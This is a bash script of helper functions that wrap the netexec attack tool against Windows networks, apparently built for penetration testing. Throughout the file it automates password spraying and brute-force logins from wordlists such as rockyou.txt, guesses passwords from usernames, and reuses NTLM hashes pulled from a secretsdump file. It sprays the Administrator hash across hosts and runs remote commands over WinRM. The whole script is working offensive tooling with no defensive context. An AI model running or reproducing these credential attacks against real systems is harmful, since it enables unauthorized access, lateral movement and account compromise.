#!/bin/bash

run_netexec() {
    if [[ -z "$netexec_protocol" ]]; then
        netexec_protocol=smb
    fi
    if [[ -z "$target_ip" ]]; then
        echo "Target IPs must be set before running netexec."
        return 1
    fi
    local netexec_user_options=""
    if [[ -z "$username" ]]; then
        username="usernames.txt"
    fi
    if [[ ! -z "$username" ]]; then
        netexec_user_options="-u $username"
        echo "Using $netexec_user_options"
    fi
    local netexec_password_options=""
    if [[ -z "$password" ]] && [[ -z "$ntlm_hash" ]]; then
        password="passwords.txt"
        if [[ ! -f "$password" ]]; then
            echo "Password file $password not found. Assuming you wanted blank password"
            password=""
        fi
    fi
    local netexec_additional_options_internal=""
    if [[ ! -z "$domain" ]]; then    
        netexec_additional_options_internal+=" -d $domain"
        echo "Using domain $domain"
    fi
    if [[ ! -f "$password" ]]; then
        netexec_password_options="-p \"$password\""
    else
        netexec_password_options="-p $password"
    fi
    echo "Using $netexec_password_options"
    if [[ ! -z "$ntlm_hash" ]] && [[ -z "$password" ]]; then
        netexec_password_options="-H $ntlm_hash"
        echo "Using NTLM hash for authentication."
    fi
    local proxychain_command=""
    if [[ ! -z "$use_proxychain" ]] && [[ "$use_proxychain" == "true" ]]; then
        proxychain_command="proxychains -q "
        echo "Running netexec with proxychains"
    fi
    local log_file=""
    if [[ -z $netexec_ignore_logs ]] || [[ $netexec_ignore_logs != "true" ]]; then
        log_file="netexec_${target_ip}_${netexec_protocol}_${netexec_user_options}_${netexec_password_options}_${netexec_additional_options}.log"
        echo "$log_file"
        log_file=$(echo "$log_file" | sed 's/[^a-zA-Z0-9._-]/_/g')
        log_file="$log_dir/$log_file"
    else
        log_file="$log_dir/trail.log"
    fi
    if [[ $netexec_ignore_logs != "true" ]] && [[ -f "$log_file" ]]; then
        echo "Log file $log_file already exists, skipping netexec."
        return 0
    fi
    if [[ ! -z $run_cmd ]] && [[ "$run_cmd" == "true" ]]; then
        netexec_additional_options_internal+=" -X \"$cmd\""
    fi
    if [[ $password == "/usr/share/wordlists/rockyou.txt" ]]; then
        netexec_additional_options_internal+=" --ignore-pw-decoding"
    fi
    eval_string="${proxychain_command}netexec $netexec_protocol $target_ip $netexec_user_options $netexec_password_options $netexec_additional_options_internal $netexec_additional_options"
    echo "$eval_string"
    eval "$eval_string" | tee >(remove_color_to_log >> "$log_file")
    #eval ${proxychain_command}netexec $netexec_protocol $target_ip $netexec_user_options $netexec_password_options $netexec_additional_options
}

run_simple_brute_list() {
    if [[ -z $username ]]; then
        echo "Username list must be provided for simple brute force."
        return 1
    fi
    if [[ ! -f $username ]]; then
        echo "Username file $username not found."
        return 1
    fi
    while read -r user; do
        run_simple_brute "$user"
    done < "$username"
}

run_simple_brute() {
    local username=$1
    if [[ -z "$username" ]]; then
        echo "Username must be provided for simple brute force."
        return 1
    fi
    echo $username > temp_passwords.txt
    echo $username | rev >> temp_passwords.txt
    echo password >> temp_passwords.txt
    password=temp_passwords.txt
    run_netexec

}

run_netexec_nobrute() {
    netexec_additional_options+=" --no-bruteforce --continue-on-success"
    run_netexec
}

run_netexec_winrm() {
    netexec_protocol="winrm"
    local winrm_cmd=$1 
    local original_cmd="$cmd"
    cmd="$winrm_cmd"
    run_cmd="true"
    netexec_ignore_logs=true
    run_netexec
    run_cmd="false"
    netexec_ignore_logs=false
    cmd="$original_cmd"
}

spray_administrator_hash() {
    if [[ -z $spray_targets ]]; then
        echo "Spray targets must be provided."
        return 1
    fi
    if [[ -z $secretsdump_file ]]; then
        echo "Secretsdump file must be provided."
        return 1
    fi
    local username="Administrator"
    local password
    local ntlm_hash=$(cat $secretsdump_file | grep Administrator | awk -F ':' '{print $4}')
    if [[ -z $ntlm_hash ]]; then
        echo "Failed to extract NTLM hash for Administrator from $secretsdump_file"
        return 1
    fi
    echo "NTLM hash for Administrator: $ntlm_hash"
    local target_ip="$spray_targets"
    local netexec_additional_options="--local-auth"
    run_netexec
}